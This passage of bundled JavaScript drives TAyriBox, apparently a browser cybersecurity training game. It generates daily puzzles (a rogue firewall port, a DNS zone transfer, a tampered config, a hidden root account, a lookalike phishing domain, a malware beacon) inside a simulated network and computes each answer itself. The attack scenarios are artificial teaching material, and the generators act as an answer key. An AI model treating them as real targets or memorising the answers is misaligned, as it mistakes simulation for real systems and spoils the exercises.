          const R = { "/": `<h1>${team}</h1><p>We will be back soon.</p>` };
          dirs.forEach((d, i) => R["/" + d] = i ? `<h1>${d}</h1><p>${r.pick(["Nothing here yet.", "Moved to the new server.", "Coming soon."])}</p>` : `<h1>${d}</h1><!-- remove before launch: ${flag} -->`);
          w.addHost({ name: "site01", ips: ["10.10.10.20"], dns: ["site.tayri.lab"], role: "Web site", services: [{ name: "nginx", site: new PageSite(R) }] });
          return e;
        }
      };
    },
    firewall(r) {
      const all = r.some([22, 25, 53, 80, 443, 993, 3306, 5432, 6379, 8080, 8443, 9090, 9200, 27017], 7), bad = all[0], ok2 = all.slice(1, 6), shut = all[6];
      return {
        title: "One rule too many",
        skill: "Firewall",
        tools: ["ufw", "cat"],
        answer: String(bad),
        form: "a port number",
        brief: `The firewall on this console should match \`policy.txt\` in your home folder. Someone added a rule that the policy does not allow. Compare the two. You can use \`sudo\` here.`,
        ask: "Which port is open against the policy?",
        build: onSoc((h2) => {
          h2.fs.put("/home/analyst/policy.txt", `Inbound policy
Allowed from anywhere: ${[...ok2].sort((a, b) => a - b).join(", ")}
Explicitly denied: ${shut}
Everything else: denied
`, { owner: "analyst" });
          h2.fw.on = true;
          h2.fw.def = "deny";
          h2.fw.touched = true;
          h2.fw.rules = r.shuffle([...ok2, bad]).map((p) => ({ act: "allow", port: String(p), from: "any" }));
          h2.fw.rules.splice(r.int(0, 5), 0, { act: "deny", port: String(shut), from: "any" });
        })
      };
    },
    zone(r) {
      const names2 = r.some(HOSTS, 8), bad = names2[0], ip = outside(r);
      return {
        title: "The name that points away",
        skill: "DNS",
        tools: ["dig"],
        answer: `${bad}.tayri.lab`,
        accept: [bad],
        form: "a host name",
        brief: `The DNS server for \`tayri.lab\` hands its whole list of names to anyone who asks for a zone transfer. That is a mistake, and today it helps you. Every company machine sits in \`10.10.x.x\`. One name was quietly changed to point somewhere else.`,
        ask: "Which name points outside the company?",
        build: (w) => {
          const e = onDesk({})(w);
          w.axfr = true;
          w.zone = { "tayri.lab": [["NS", "ns1.tayri.lab"], ["MX", "mx.tayri.lab"]] };
          for (const n of r.shuffle(names2)) w.zone[`${n}.tayri.lab`] = [["A", n === bad ? ip : `10.10.${r.pick([10, 20])}.${r.int(20, 220)}`]];
          return e;
        }
      };
    },
    tampered(r) {
      const names2 = r.some(["sshd.conf", "nginx.conf", "hosts.allow", "sudoers.bak", "login.defs", "resolv.conf", "rsyslog.conf", "pam.conf", "crontab.txt", "sysctl.conf"], 7), bad = r.pick(names2), body = (n) => `# ${n}
revision = ${r.int(100, 999)}
owner = ${r.pick(PEOPLE2)}
mode = strict
`;
      const F = {};
      const sums = names2.map((n) => {
        const c3 = body(n);
        F["configs/" + n] = n === bad ? c3.replace("mode = strict", "mode = strlct") : c3;
        return `${sha2562(c3)}  ${n}`;
      }).join("\n") + "\n";
      return {
        title: "Seven files, one lie",
        skill: "Integrity",
        tools: ["cd", "sha256sum"],
        answer: bad,
        accept: ["configs/" + bad],
        form: "a file name",
        brief: `The \`configs\` folder holds seven settings files and \`SHA256SUMS\`, a list of fingerprints taken when everything was known to be good. One file has been changed since then. The change is small enough to miss by eye.`,
        ask: "Which file was changed?",
        build: onDesk({ ...F, "configs/SHA256SUMS": sums })
      };
    },
    secondroot(r) {
      const who = r.some(PEOPLE2, 6), bad = `${r.pick(["sys", "svc", "app", "net"])}-${r.pick(["update", "print", "maint", "monitor", "backup", "audit", "relay"])}`;
      return {
        title: "Two kings",
        skill: "Accounts",
        tools: ["cat", "awk", "cut"],
        answer: bad,
        form: "a user name",
        brief: `On Linux the name "root" is only a label. What gives an account full control is its **user ID**. An attacker created an account on this console that looks dull but has the same power as root.`,
        ask: "What is the name of the hidden admin account?",
        build: onSoc((h2) => {
          const at = r.int(1, 5);
          who.forEach((u, i) => {
            if (i === at) h2.addUser(bad, { uid: 0, gecos: "System service" });
            h2.addUser(u, { uid: 1001 + i });
          });
        })
      };
    },
    lookalike(r) {
      const fake = r.next() < 0.5 ? r.pick(["tayrl", "tayrii", "tyari", "taryi", "tayr1", "tayri-lab", "tayry"]) + ".lab" : `tayri${r.pick(["-support", "-mail", "-login", ".lab", "-hr", "-it"])}.example`, who = r.some(PEOPLE2, 6), bad = r.int(0, 5);
      const S = r.shuffle([["Lunch on Thursday", "Same place as last time?"], ["Meeting notes", "Notes from this morning are on the wiki."], ["Your password expires today", "Sign in now to keep your account active."], ["New badge photos", "Please drop by the front desk this week."], ["Invoice question", "Could you check line four for me?"], ["Server window tonight", "The build server restarts at 22:00."]]);
      const F = {};
      who.forEach((u, i) => F[`mail/${i + 1}.eml`] = `From: ${u}@${i === bad ? fake : "tayri.lab"}
To: learner@tayri.lab
Subject: ${S[i][0]}

${S[i][1]}

${u}
`);
      return {
        title: "Almost the right address",
        skill: "Phishing",
        tools: ["cat", "grep"],
        answer: fake,
        accept: [`${who[bad]}@${fake}`],
        form: "a domain name",
        brief: `Six messages are waiting in the \`mail\` folder, all claiming to come from colleagues at \`tayri.lab\`. One was sent from a domain made to look like it. An urgent subject line proves nothing either way, so check the sender.`,
        ask: "Which domain did the fake message come from?",
        build: onDesk(F)
      };
    },
    subnet(r) {
      const bits = r.int(20, 30), size = 2 ** (32 - bits), base = 10 * 2 ** 24 + r.int(0, 255) * 65536 + r.int(0, 255) * 256 + r.int(0, 255), net = Math.floor(base / size) * size, host = net + r.int(1, size - 2);
      const ip = (n) => [24, 16, 8, 0].map((s2) => Math.floor(n / 2 ** s2) % 256).join(".");
      const Q = r.pick([["What is the network address?", ip(net), "an IP address"], ["What is the broadcast address?", ip(net + size - 1), "an IP address"], ["What is the last address a machine can use?", ip(net + size - 2), "an IP address"], ["How many machines can this subnet hold?", String(size - 2), "a number"]]);
      return {
        title: "Draw the border",
        skill: "Networking",
        tools: ["pen and paper"],
        answer: Q[1],
        form: Q[2],
        brief: `A machine has the address \`${ip(host)}/${bits}\`. The number after the slash says how many of the 32 bits name the network. The bits that are left number the machines inside it, and the first and last address of every subnet are reserved.`,
        ask: Q[0],
        build: onDesk({ "address.txt": `${ip(host)}/${bits}
` })
      };
    },
    beacon(r) {
      const c22 = `${r.pick(["api", "cdn", "sync", "telemetry"])}.${r.pick(CODE)}${r.int(10, 99)}.example`, box = `10.10.20.${r.int(20, 60)}`, step = r.pick([60, 90, 120]), start = r.int(2e4, 5e4), L2 = [];
      for (let i = 0; i < 24; i++) L2.push([start + i * step, box, c22]);
      const others = uniq(9, () => `10.10.20.${r.int(61, 200)}`), sites = ["shop.tayri.lab", "mail.tayri.lab", "wiki.tayri.lab", "files.tayri.lab", "weather.example", "news.example", "maps.example", "music.example", "time.example", "video.example", "search.example", "books.example"];
      for (let i = 0; i < 110; i++) L2.push([start + r.int(0, 24 * step), r.pick([box, ...others]), r.pick(sites)]);
      const log = L2.sort((a, b) => a[0] - b[0]).map(([t2, c3, n]) => `${clock(t2)} client=${c3} query=${n} type=A`).join("\n") + "\n";
      return {
        title: "A pulse in the noise",
        skill: "Threat hunting",
        tools: ["cut", "sort", "uniq", "grep"],
        answer: c22,
        form: "a domain name",
        brief: `Malware often calls home on a timer. People do not. \`dns.log\` lists every name the office looked up, with the time. One machine asks for the same unfamiliar name again and again, with exactly the same gap each time.`,
        ask: "Which domain is the malware calling?",
        build: onDesk({ "dns.log": log })
      };
    }
  };
  var KIND_IDS = Object.keys(KINDS);
  var orderOf = (block) => new Rng("order:" + block).shuffle(KIND_IDS);
  function kindFor(day) {
    const n = dayNum(day), size = KIND_IDS.length, block = Math.floor(n / size), order = orderOf(block);
    if (order[0] === orderOf(block - 1)[size - 1]) [order[0], order[1]] = [order[1], order[0]];
    return order[n - block * size];
  }
  function dailyFor(day) {
    const id = kindFor(day);
    const q = KINDS[id](new Rng(`${id}:${day}`), day);
    const tidy = (s2) => String(s2).trim().toLowerCase().replace(/\.$/, "");
    const ok2 = new Set([q.answer, ...q.accept || []].map(tidy));
    return { ...q, id, day, accepted: [q.answer, ...q.accept || []], check: (s2) => ok2.has(tidy(s2)) };
  }

  // src/ui/insignia.js
  var uid = 0;
  function insignia(tier, size = 40) {
    const id = "ins" + ++uid, group = Math.floor(tier / 3), n = tier % 3 + 1, steel = `url(#${id}s)`;
    const chev = Array.from({ length: n }, (_, i) => {
      const y = 50 - i * 8;
      return `<path d="M18 ${y - 9}L32 ${y}L46 ${y - 9}V${y - 4.5}L32 ${y + 4.5}L18 ${y - 4.5}Z" fill="${steel}" stroke="#000" stroke-opacity=".55" stroke-width=".6"/>`;
    }).join("");
    const top = 38 - n * 8 + 8;
    const blade = `<path d="M32 8L34.4 13V${top}H29.6V13Z" fill="${steel}" stroke="#000" stroke-opacity=".55" stroke-width=".5"/><path d="M32 9V${top}" stroke="#000" stroke-opacity=".4" stroke-width=".6"/>`;
    const wings = '<path d="M13 19L24 14V18L13 23.5ZM13 26L24 21V24.6L13 30.2ZM51 19L40 14V18L51 23.5ZM51 26L40 21V24.6L51 30.2Z" fill="' + steel + '" stroke="#000" stroke-opacity=".5" stroke-width=".5"/>';
    const body = tier >= 9 ? "" : chev + (group >= 1 ? blade : "") + (group >= 2 ? wings : "");
    const svg2 = `<svg viewBox="0 0 64 66" aria-hidden="true"><defs>
    <linearGradient id="${id}s" x1="0" y1="0" x2="0" y2="1"><stop offset="0" stop-color="#e6e8ea"/><stop offset=".5" stop-color="#9da1a6"/><stop offset="1" stop-color="#5a5e64"/></linearGradient>
    <linearGradient id="${id}p" x1="0" y1="0" x2=".4" y2="1"><stop offset="0" stop-color="#34373c"/><stop offset=".55" stop-color="#17181b"/><stop offset="1" stop-color="#0a0a0c"/></linearGradient></defs>
    <path d="M32 2L59 11V34C59 48 47 58 32 64C17 58 5 48 5 34V11Z" fill="url(#${id}p)" stroke="${steel}" stroke-width="${1.4 + group * 0.5}"/>
    <path d="M32 6L55 13.8V34C55 45.6 45 54.4 32 59.8C19 54.4 9 45.6 9 34V13.8Z" fill="none" stroke="var(--arch)" stroke-opacity="${0.35 + group * 0.2}" stroke-width=".9"/>${body}</svg>`;
    const el2 = h("span", { class: "insignia", style: { width: size + "px", height: Math.round(size * 1.03) + "px" }, html: svg2 });
    if (tier >= 9) el2.append(h("img", { src: "brand.png", alt: "" }));
    return el2;
  }

  // src/ui/daily.js
  var mmss = (s2) => `${Math.floor(s2 / 60)}:${String(Math.floor(s2 % 60)).padStart(2, "0")}`;
  var nice = (key) => (/* @__PURE__ */ new Date(key + "T12:00:00")).toLocaleDateString("en-GB", { weekday: "long", day: "numeric", month: "long" });
  function untilMidnight(now) {
    const e = new Date(now);
    e.setHours(24, 0, 0, 0);
    const m2 = Math.max(1, Math.ceil((e - now) / 6e4));
    return m2 >= 60 ? `${Math.floor(m2 / 60)} h ${m2 % 60} min` : `${m2} min`;
  }
  function dailyChip(prog, onOpen2) {
    const node = h("button", { class: "pchip day", onclick: onOpen2 });
    const draw = () => {
      const done = !!prog.days[prog.today], s2 = prog.streak;
      node.innerHTML = "";
      node.classList.toggle("open", !done);
      node.title = done ? "Daily challenge solved. Open it again" : s2 ? `Solve today's challenge to keep your ${s2} day streak` : "Open today's challenge";
      node.append(...[h("span", { class: "ic", html: PICON.day }), h("span", {}, "Daily"), s2 && h("b", {}, String(s2)), !done && h("i", { class: "todo" })].filter(Boolean));
    };
    return { node, draw };
  }
  function DailyApp(session2, prog, puzzle) {
    const t0 = Date.now();
    let tries = 0, over = !!prog.days[puzzle.day];
    const input = h("input", { placeholder: puzzle.form, spellcheck: "false", autocomplete: "off", "aria-label": puzzle.ask });
    const msg = h("div", { class: "dy-msg", role: "status" }), foot = h("div", { class: "dy-foot" }), time = h("span", {}, "0:00");
    const drawFoot = () => {
      foot.innerHTML = "";
      const s2 = prog.streak, today = puzzle.day === prog.today;
      foot.append(weekRow(prog), h("div", { class: "dy-s" }, h("b", {}, String(s2)), h("span", {}, "day streak"), h("small", {}, over ? today ? `Next challenge in ${untilMidnight(prog.now())}` : "Today's challenge is ready" : `Worth ${XP.daily(prog.streakIf(puzzle.day))} XP`)));
    };
    const answer = (v) => {
      if (!v.trim()) return;
      const good = puzzle.check(v);
      if (over) {
        say2(good, good ? "Correct. You already solved this one, so it pays no more XP." : "Not that.");
        return;
      }
      tries++;
      if (!good) {
        say2(false, `"${v.trim().slice(0, 40)}" is not it. Try again as often as you like.`);
        return;
      }
      over = true;
      const secs = (Date.now() - t0) / 1e3;
      clearInterval(tick);
      time.textContent = mmss(secs);
      const got = prog.daily(puzzle.day, { secs, tries });
      input.value = puzzle.answer;
      say2(true, `Solved in ${mmss(secs)} with ${tries === 1 ? "one answer" : tries + " answers"}. +${got} XP`);
      drawFoot();
    };
    const say2 = (ok2, text) => {
      msg.className = "dy-msg " + (ok2 ? "ok" : "no");
      msg.textContent = text;
    };
    input.addEventListener("keydown", (e) => {
      if (e.key === "Enter") answer(input.value);
    });
    const node = h(
      "div",
      { class: "daily" },
      h("div", { class: "lesson-h" }, h("div", { class: "track" }, `Daily challenge \xB7 ${puzzle.skill}`), h("h2", {}, puzzle.title), h("div", { class: "dy-when" }, nice(puzzle.day), over ? null : time)),
      h(
        "div",
        { class: "lesson-body" },
        h("div", { html: md(puzzle.brief) }),
        h("div", { class: "dy-tools" }, "Useful here: ", ...puzzle.tools.map((t2) => h("code", {}, t2))),
        h("div", { class: "dy-q" }, h("label", {}, puzzle.ask), h("div", { class: "dy-a" }, input, h("button", { onclick: () => answer(input.value) }, "Answer")), msg)
      ),
      foot
    );
    drawFoot();
    if (over) say2(true, "You already solved this one. Play it again if you like.");
    const tick = setInterval(() => {
      if (!over) time.textContent = mmss((Date.now() - t0) / 1e3);
    }, 1e3);
    const off = session2.w.on((e) => {
      if (e.type === "flag") {
        input.value = e.v;
        answer(e.v);
      }
    });
    return { icon: PICON.day, title: "Daily challenge", sub: puzzle.day, node, dispose: () => {
      off();
      clearInterval(tick);
    } };
  }

  // src/ui/progress.js
  var svg = (p) => `<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">${p}</svg>`;
  var PICON = {
    day: svg('<rect x="4" y="5" width="16" height="15" rx="2"/><path d="M4 10h16M8 3v4M16 3v4M9 15l2 2 4-4"/>'),
    flame: svg('<path d="M12 3c1 4 5 5.500 5 10.500a5 5 0 0 1-10 0c0-2 1-3 2-4 .3 1.500 1 2 1.500 2C11 9 10 6 12 3z"/>'),
    rank: svg('<path d="M12 3l8 3v6c0 4.500-3.500 7.500-8 9-4.500-1.500-8-4.500-8-9V6z"/><path d="M8 11l4 3 4-3M8 8l4 3 4-3"/>'),
    lock: svg('<rect x="5" y="11" width="14" height="9" rx="2"/><path d="M8 11V8a4 4 0 0 1 8 0v3"/>')
  };
  var icon = (k) => PICON[k] || ICON[k] || ICON.check;
  var n0 = (n) => n.toLocaleString("en-US");
  var fill = (pct) => h("div", { class: "xpbar" }, h("i", { style: { width: Math.round(Math.min(1, pct) * 100) + "%" } }));
  function weekRow(prog, today = prog.today) {
    const t2 = dayNum(today);
    return h("div", { class: "week" }, ...Array.from({ length: 7 }, (_, i) => {
      const k = keyOfNum(t2 - 6 + i), on = !!prog.days[k];
      return h("div", { class: "d" + (on ? " on" : "") + (i === 6 ? " today" : ""), title: `${k}: ${on ? "solved" : i === 6 ? "open" : "missed"}` }, h("span", { class: "b", html: on ? ICON.check : "" }), h("span", {}, ["Sun", "Mon", "Tue", "Wed", "Thu", "Fri", "Sat"][(/* @__PURE__ */ new Date(k + "T00:00:00Z")).getUTCDay()]));
    }));
  }
  function ProfileApp(prog) {
    const node = h("div", { class: "profile" });
    const render = () => {
      const r = prog.rank, days = Object.keys(prog.days).length;
      const at = node.scrollTop;
      node.innerHTML = "";
      node.append(h("div", { class: "pf-head" }, insignia(r.tier, 92), h(
        "div",
        { class: "pf-id" },
        h("div", { class: "k" }, `Rank ${r.tier + 1} of ${RANKS.length}`),
        h("h2", {}, r.name),
        fill(r.pct),
        h("div", { class: "pf-xp" }, h("b", {}, `${n0(prog.xp)} XP`), h("span", {}, r.next ? `${n0(r.next.at - prog.xp)} XP to ${r.next.name}` : "Highest rank reached"))
      )));
      const stat = (v, l2) => h("div", {}, h("b", {}, String(v)), h("span", {}, l2));
      node.append(h("div", { class: "pf-stats" }, stat(prog.missions.filter((m2) => prog.done.has(m2.id)).length + "/" + prog.missions.length, "missions"), stat(prog.streak, "day streak"), stat(prog.best, "best streak"), stat(days, "dailies solved"), stat(prog.stat("liveWins"), "defenses won")));
      node.append(h("h3", {}, "Ranks"), h("div", { class: "pf-ranks" }, ...RANKS.map((x) => h("div", { class: "rk" + (x.tier < r.tier ? " past" : x.tier === r.tier ? " now" : ""), title: `${n0(x.at)} XP` }, insignia(x.tier, 38), h("span", {}, x.name), h("small", {}, n0(x.at))))));
      const got = prog.achievements.filter((a) => prog.has(a.id));
      node.append(h("h3", {}, `Achievements ${got.length}/${prog.achievements.length}`));
      const list2 = [...prog.achievements].sort((a, b) => prog.has(b.id) - prog.has(a.id));
      node.append(h("div", { class: "pf-ach" }, ...list2.map((a) => {
        const has2 = prog.has(a.id), [n, of] = a.progress(prog);
        return h("div", { class: "ach" + (has2 ? " got" : "") }, h("span", { class: "ai", html: icon(has2 ? a.icon : "lock") }), h("div", {}, h("b", {}, a.name), h("p", {}, a.desc), !has2 && of > 1 && fill(n / of)), h("span", { class: "ax" }, !has2 && of > 1 ? `${n}/${of}` : `+${a.xp}`));
      })));
      node.scrollTop = at;
    };
    const off = prog.on(() => setTimeout(render, 0));
    render();
    return { icon: PICON.rank, title: "Rank and achievements", sub: "", node, focus: () => {
    }, dispose: off };
  }
  function mountProgress(wm2, prog, { openProfile: openProfile2, openDaily }) {
    const ask2 = (what, run) => () => {
      if (wm2.may(what)) run();
    };
    const chip = h("button", { class: "pchip", onclick: ask2("run:Rank and achievements", openProfile2) });
    const daily = dailyChip(prog, ask2("run:Daily challenge", openDaily));
    wm2.bar.insertBefore(h("div", { class: "pchips" }, daily.node, chip), wm2.trayEls);
    const draw = () => {
      const r = prog.rank;
      chip.innerHTML = "";
      chip.title = `${r.name}, ${n0(prog.xp)} XP. Open rank and achievements`;
      chip.append(insignia(r.tier, 20), h("span", {}, r.name), fill(r.pct));
      daily.draw();
    };
    draw();
    setInterval(daily.draw, 3e4);
    let gained = 0, labels = [], timer = null;
    prog.on((e) => {
      if (e.type === "xp") {
        gained += e.gained;
        if (e.label) labels.push(e.label);
        clearTimeout(timer);
        timer = setTimeout(() => {
          const t2 = h("span", {}, `  ${labels[0] || ""}`);
          toast(wm2, "xp", h("b", {}, `+${n0(gained)} XP`), t2);
          gained = 0;
          labels = [];
          draw();
        }, 250);
      }
      if (e.type === "achievement") setTimeout(() => toast(wm2, "ach-t", h("span", { class: "ai", html: icon(e.a.icon) }), h("div", {}, h("small", {}, "Achievement"), h("b", {}, e.a.name)), h("span", { class: "ax" }, `+${e.a.xp} XP`)), 700);
      if (e.type === "rank") setTimeout(() => {
        draw();
        whenFree(wm2, () => promote(e.rank));
      }, 1100);
      setTimeout(draw, 0);
    });
    if (prog.isNew && prog.recovered) whenFree(wm2, () => wm2.toast(`<b>Your finished missions now count.</b> ${n0(prog.xp)} XP makes you ${prog.rank.name}.`, "warn"));
  }
  function whenFree(wm2, fn) {
    if (!wm2.gate && !document.querySelector("#boot")) fn();
    else setTimeout(() => whenFree(wm2, fn), 400);
  }
  function toast(wm2, cls, ...kids) {
    const t2 = h("div", { class: "toast " + cls }, ...kids);
    wm2.toasts.append(t2);
    setTimeout(() => {
      t2.style.transition = "opacity .4s";
      t2.style.opacity = "0";
      setTimeout(() => t2.remove(), 400);
    }, 4200);
  }
  function promote(rank2) {
    document.querySelector("#promote")?.remove();
    const o = h("div", { id: "promote", role: "status" }, h("div", { class: "band" }, insignia(rank2.tier, 128), h("div", { class: "tx" }, h("span", {}, "New rank"), h("strong", {}, rank2.name))));
    const end = () => {
      window.removeEventListener("keydown", end, true);
      clearTimeout(t2);
      o.classList.add("out");
      setTimeout(() => o.remove(), 450);
    };
    const t2 = setTimeout(end, 4200);
    setTimeout(() => window.addEventListener("keydown", end, true), 700);
    document.body.append(o);
  }

  // src/ui/app.js
  var DONE = new Set(JSON.parse(localStorage.getItem("ch-done") || "[]"));
  var saveDone = () => localStorage.setItem("ch-done", JSON.stringify([...DONE]));
  var progression = new Progression({ storage: localStorage, missions: MISSIONS, tracks: TRACKS, done: DONE });
  window.addEventListener("bp-complete", ({ detail: d }) => {
    if (d?.kind === "chapter") progression.chapter(d.id, d.level);
    else {
      const m2 = byId2(d?.id);
      if (m2) progression.mission(m2, d.level);
    }
  });
  window.addEventListener("bp-campaign-end", () => progression.campaign());
  var wm;
  var session;
  var redteam;
  var liveTray;
  var campaign;
  function clearAll() {
    if (redteam) {
      redteam.stop();
      redteam = null;
    }
    if (session) {
      session.dispose();
      session = null;
    }
    liveTray = null;
    wm.setTray([]);
    wm.wss = Array.from({ length: 5 }, () => []);
    wm.cur = 0;
    wm.focus = null;
    wm.layout();
  }
  function newTerm(ws = wm.cur) {
    if (!session) return;
    return wm.open(TermApp(session, session.entry, wm), { ws, tag: "term" });
  }
  function openMissions() {
    const app = BrowserApp(DONE, (m2) => startMission(m2), () => campaign.open());
    wm.open(app, { tag: "missions" });
  }
  function startMission(m2, run = {}) {
    clearAll();
    const w = newWorld({ speed: 1 });
    const r = m2.build(w);
    session = new Session({ w, mission: m2, entry: r.entry, kind: "mission" });
    session.onWin = () => {
      const level = session.easiest, first = recordLevel(m2.id, level);
      if (!run.onWin) {
        DONE.add(m2.id);
        saveDone();
        wm.toast(`<b>Mission complete:</b> ${m2.title}. Well done.`, "good");
      }
      window.dispatchEvent(new CustomEvent("bp-complete", { detail: { kind: run.onWin ? "chapter" : "mission", id: m2.id, level, first } }));
      run.onWin?.(level);
    };
    wm.open(LessonApp(session, wm), { ws: 0, tag: m2.track.toLowerCase() });
    const term = newTerm(0);
    if (r.siem || m2.siem || m2.track === "Defense") {
      wm.open(LogApp(session, wm), { ws: 1, tag: "logs" });
      wm.open(AlertApp(session, wm), { ws: 1, tag: "alerts" });
    }
    wm.open(MapApp(session, wm), { ws: 2, tag: "map" });
    if (m2.onLogQuery) session.onLogQuery = (q, res) => {
      m2.onLogQuery(q, res, session.progress);
      session.onCheck?.();
      session.w.emit("query");
    };
    if (m2.verify) session._verifyTimer = setInterval(() => {
      m2.verify(w);
      session.onCheck?.();
    }, 1200);
    const oldDispose = session.dispose.bind(session);
    session.dispose = () => {
      clearInterval(session._verifyTimer);
      oldDispose();
    };
    wm.goWs(0);
    if (r.autorun && term) {
      const s2 = session;
      setTimeout(() => {
        if (session === s2) term.app.term.runCanned(r.autorun, r.autoAnswers);
      }, 350);
    }
    if (run.onStart) run.onStart(session, r);
    else wm.toast(`Started: <b>${m2.title}</b>`, "");
  }
  function startSandbox() {
    clearAll();
    const sb = buildSandbox();
    session = new Session({ w: sb.w, entry: sb.entry, targets: sb.targets, flags: sb.flags, kind: "sandbox" });
    session.onFlag = (v, ok2) => {
      if (ok2) countFlag(v);
      if (ok2) wm.toast(`<b>Flag captured</b> \u2014 ${session.flagsFound.size}/${session.targets.length}`, "good");
      if (session.flagsFound.size === session.targets.length) wm.toast("<b>All flags captured \u2014 TAyriBox cleared!</b>", "good");
    };
    newTerm(0);
    wm.open(MapApp(session, wm), { ws: 0, tag: "map" });
    wm.open(ScoreApp(session, wm), { ws: 1, tag: "flags" });
    wm.open(HelpApp(), { ws: 1 });
    wm.goWs(0);
    wm.toast("<b>TAyriBox free-play</b> \u2014 4 machines, 8 flags. Start with: nmap -sn 10.10.10.0/24", "");
  }
  function countFlag(v) {
    const t2 = session.targets.find((x) => x.flag === v);
    if (!t2 || (session._counted ??= /* @__PURE__ */ new Set()).has(v)) return;
    session._counted.add(v);
    progression.flag(t2.name);
    if (session._counted.size === session.targets.length) progression.sweep();
  }
  function startDaily() {
    clearAll();
    const puzzle = dailyFor(progression.today), w = newWorld({ speed: 1 }), entry = puzzle.build(w);
    session = new Session({ w, entry, flags: puzzle.accepted, kind: "daily" });
    wm.open(DailyApp(session, progression, puzzle), { ws: 0, tag: "daily" });
    newTerm(0);
  }
  function openProfile() {
    for (const [i, ws] of wm.wss.entries()) {
      const w = ws.find((x) => x.tag === "rank");
      if (w) {
        wm.goWs(i);
        wm.setFocus(w);
        return;
      }
    }
    wm.open(ProfileApp(progression), { tag: "rank" });
  }
  function startLive() {
    clearAll();
    const L2 = buildLive({ speed: 1 });
    session = new Session({ w: L2.w, entry: L2.entry, kind: "live", targets: [] });
    const scoreState = { ended: false };
    redteam = new RedTeam(L2.w, L2.web, {
      pace: 1,
      onNarrate: ({ sev, text }) => wm.toast(text, sev === "high" ? "bad" : sev === "med" ? "warn" : ""),
      onEnd: ({ win, reason }) => {
        scoreState.ended = true;
        endLive(win, reason);
      }
    });
    wm.open(AlertApp(session, wm), { ws: 0, tag: "alerts" });
    wm.open(LogApp(session, wm), { ws: 0, tag: "logs" });
    newTerm(0);
    wm.open(MapApp(session, wm), { ws: 1, tag: "map" });
    liveTray = h("div", { class: "tray live" }, h("span", { class: "dot" }), h("b", {}, "RED TEAM LIVE"));
    const pauseBtn = h("button", { class: "tray", onclick: () => {
      L2.w.paused = !L2.w.paused;
      pauseBtn.innerHTML = L2.w.paused ? "\u25B6 Resume" : "\u23F8 Pause";
    } }, "\u23F8 Pause");
    wm.setTray([liveTray, pauseBtn]);
    wm.goWs(0);
    redteam.start();
    wm.toast("<b>Live defense started.</b> You are the analyst on the SOC. Open a terminal and stop them. Try: ssh ops@web01", "warn");
    session._live = L2;
  }
  function endLive(win, reason) {
    progression.live({ win, clean: !redteam?.narrated.login });
    wm.setTray([h("div", { class: "tray" }, h("b", { style: { color: win ? "var(--green)" : "var(--red)" } }, win ? "\u2713 DEFENDED" : "\u2717 BREACHED"))]);
    wm.toast(`<b>${win ? "You held the line!" : "They got in."}</b> ${reason}`, win ? "good" : "bad");
  }
  function openGlossary(id, ctx) {
    if (!wm.may("run:Glossary")) return false;
    const ws = wm.wss.findIndex((l2) => l2.some((x) => x.app.glossary));
    if (ws < 0) {
      wm.open(GlossaryApp(id, ctx), { tag: "glossary" });
      return true;
    }
    const win = wm.wss[ws].find((x) => x.app.glossary);
    if (ctx && ws !== wm.cur) {
      wm.wss[ws].splice(wm.wss[ws].indexOf(win), 1);
      wm.wss[wm.cur].push(win);
      wm.layout();
    } else wm.goWs(ws);
    if (id) win.app.show(id, { ctx });
    wm.setFocus(win);
    return true;
  }
  function registerLauncher() {
    const L2 = [
      { name: "Terminal", icon: ICON.term, desc: "Super+Enter", run: () => {
        if (!session) startSandbox();
        newTerm();
      } },
      { name: "Missions", icon: ICON.book, desc: "guided lessons", run: () => openMissions() },
      { name: "Story campaign", icon: ICON.play, desc: "The Ninth Night", run: () => campaign.open() },
      { name: "TAyriBox free-play", icon: ICON.target, desc: "attack the lab network", run: () => startSandbox() },
      { name: "Live defense (red vs blue)", icon: ICON.swords, desc: "realtime", run: () => startLive() },
      { name: "Daily challenge", icon: PICON.day, desc: "new every day", run: () => startDaily() },
      { name: "Rank and achievements", icon: PICON.rank, desc: "your progress", run: () => openProfile() },
      { name: "Log Search", icon: ICON.log, desc: "SOC", run: () => session && wm.open(LogApp(session, wm), { tag: "logs" }) },
      { name: "Alerts", icon: ICON.bell, desc: "detections", run: () => session && wm.open(AlertApp(session, wm), { tag: "alerts" }) },
      { name: "Network Map", icon: ICON.map, desc: "topology", run: () => session && wm.open(MapApp(session, wm), { tag: "map" }) },
      { name: "Flags", icon: ICON.flag, desc: "scoreboard", run: () => session && session.targets.length && wm.open(ScoreApp(session, wm), { tag: "flags" }) },
      { name: "Color theme", icon: ICON.palette, desc: "change the look", run: () => wm.themes.show() },
      { name: "Guided tour", icon: ICON.shield, desc: "with the Arch Knight", run: () => runTour() },
      { name: "Glossary", icon: ICON.glossary, desc: "F1 \xB7 terms explained", run: () => openGlossary() },
      { name: "Help", icon: ICON.help, desc: "how to use this", run: () => wm.open(HelpApp()) }
    ];
    L2.forEach((i) => wm.addLaunch(i));
  }
  function home() {
    startSandbox();
    openMissions();
    wm.open(HelpApp(), { ws: wm.cur });
    wm.goWs(0);
  }
  function runTour() {
    return startTour({ wm, session: () => session, home, lab: startSandbox, missions: openMissions, mission: (id) => startMission(byId2(id)) });
  }
  var BOOT = ["[ OK ] Reached target TAyriBox base system", "[ OK ] Started simulated network 10.10.10.0/24", "[ OK ] Started lab web + database services", "[ OK ] Loaded detection rules", "[ OK ] Mounted self-contained sandbox (no real network access)", "[ OK ] Started tiling desktop"];
  async function boot() {
    const logEl = el("#boot .log");
    for (const l2 of BOOT) {
      logEl.append(h("div", { html: l2.replace("[ OK ]", '<span class="ok">[ OK ]</span>') }));
      await new Promise((r) => setTimeout(r, 230));
    }
    await new Promise((r) => setTimeout(r, 350));
    const b = el("#boot");
    b.style.opacity = "0";
    setTimeout(() => b.remove(), 500);
  }
  async function main() {
    const SQL2 = await window.initSqlJs({ locateFile: () => "sql-wasm.wasm" });
    setSQL(SQL2);
    wm = new WM(el("#root"));
    campaign = new Campaign({ wm, startMission, clearAll, startSandbox });
    registerLauncher();
    initGlossary({ open: openGlossary });
    wm.addBarButton(h("button", { title: "Look up a term or command (F1)", onclick: () => openGlossary() }, h("span", { html: ICON.glossary }), "Glossary"));
    mountProgress(wm, progression, { openProfile, openDaily: startDaily });
    const first = !tourSeen();
    if (first) {
      startSandbox();
      await boot();
      runTour();
      return;
    }
    await boot();
    home();
  }
  window.addEventListener("unhandledrejection", (e) => {
    if (e.reason && e.reason.name === "AbortError") e.preventDefault();
  });
  window.addEventListener("DOMContentLoaded", main);
